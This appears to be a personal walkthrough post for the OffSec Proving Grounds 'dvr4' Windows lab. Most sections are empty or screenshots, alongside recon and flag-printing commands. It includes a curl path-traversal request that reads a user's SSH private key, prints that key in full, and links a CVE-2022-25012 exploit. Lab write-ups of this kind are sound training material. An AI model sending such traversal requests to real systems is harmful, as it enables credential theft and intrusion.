---
layout: post
title: "Offsec Proving Grounds - Dvr4 Walkthrough"
subtitle: "Intermediate Difficulty"
date: 2026-01-21
author: "May Azcarraga"
categories: [security, penetration-testing]
tags: [offsec, proving-grounds, windows]
img: ":2026-01-21-dvr4/Pasted-image-20260121171400.png"
image_viewer_on: true
image_lazy_loader_on: true
---

## Overview

**dvr4** — Windows · Intermediate Difficulty

Attack surface: multiple vulnerability classes.

**local.txt:** `hostname && whoami.exe && type C:\Users\viewer\Desktop\local.txt && ipconfig`
**proof.txt:** `![:img](:2026-01-21-dvr4/Pasted-image-20260121192053.png)`

# Name - 192.168.XX.XX

IP:
OS:
Web-Technology: 
Users & Credentials (any):

**Linux**
find loot
```
find . -type -f -name "*.txt"
```
```
hostname && whoami && cat /root/proof.txt && ip a
```
**Windows**
find loot
```
for /R ".\" %A in (*.txt) do echo %~fA %~zA) | findstr /v"echo
```
```
hostname && whoami.exe && type C:\Users\Administrator\Desktop\proof.txt && ipconfig
```
```
hostname; whoami; Get-Content C:\Users\Administrator\Desktop\proof.txt; Get-FileHash C:\Users\Administrator\Desktop\proof.txt -Algorithm MD5; ipconfig
```
local.txt flag:
hostname && whoami.exe && type C:\Users\viewer\Desktop\local.txt && ipconfig

![:img](:2026-01-21-dvr4/Pasted-image-20260121175626.png)
proof.txt flag:
![:img](:2026-01-21-dvr4/Pasted-image-20260121192053.png)
## To Try



## Findings



# Recon

## Nmap
```bash
rustscan -a $ip --accessible -r 1-65535 --ulimit 5000 -- -A -sC -sV
```
```
feroxbuster -u http://$ip -C 403 404 405 503 -x php,txt,json,docx,html -t 5 -r -q
```
```
grep -nir "" /usr/share/wordlists/seclists
```
## Web Service Enumeration


### Nikto

### Wfuzz

#### Files / (web root)

#### Directories / (Web root)

# Other

![:img](:2026-01-21-dvr4/Pasted-image-20260121171400.png)![:img](:2026-01-21-dvr4/Pasted-image-20260121171447.png)

![:img](:2026-01-21-dvr4/Pasted-image-20260121171529.png)

![:img](:2026-01-21-dvr4/Pasted-image-20260121172315.png)![:img](:2026-01-21-dvr4/Pasted-image-20260121172329.png)


![:img](:2026-01-21-dvr4/Pasted-image-20260121174431.png)

```
┌──(kali㉿kali)-[~/offsec/PG/Windows/dvr4]
└─$ curl "http://$ip:8080/WEBACCOUNT.CGI?OkBtn=++Ok++&RESULTPAGE=..%2F..%2F..%2F..%2F..%2F..%2F..%2F..%2F..%2F..%2F..%2F..%2F..%2F..%2F..%2F..%2FUsers%2FViewer%2F.ssh%2Fid_rsa"
-----BEGIN OPENSSH PRIVATE KEY-----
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
-----END OPENSSH PRIVATE KEY-----
```

![:img](:2026-01-21-dvr4/Pasted-image-20260121175433.png)![:img](:2026-01-21-dvr4/Pasted-image-20260121175443.png)

![:img](:2026-01-21-dvr4/Pasted-image-20260121175506.png)

https://github.com/s3l33/CVE-2022-25012
![:img](:2026-01-21-dvr4/Pasted-image-20260121192843.png)
![:img](:2026-01-21-dvr4/Pasted-image-20260121181459.png)
ECB453D16069F641E03BD9BD956BFE36BD8F3CD9D9A8

![:img](:2026-01-21-dvr4/Pasted-image-20260121181518.png)

rm -f /home/kali/.nxc/workspaces/default/smb.db

![:img](:2026-01-21-dvr4/Pasted-image-20260121183028.png)

![:img](:2026-01-21-dvr4/Pasted-image-20260121192134.png)

![:img](:2026-01-21-dvr4/Pasted-image-20260121192421.png)
![:img](:2026-01-21-dvr4/Pasted-image-20260121192532.png)
https://www.blackhillsinfosec.com/impacket-cheatsheet/

![:img](:2026-01-21-dvr4/Pasted-image-20260122202022.png)
![:img](:2026-01-21-dvr4/Pasted-image-20260122202038.png)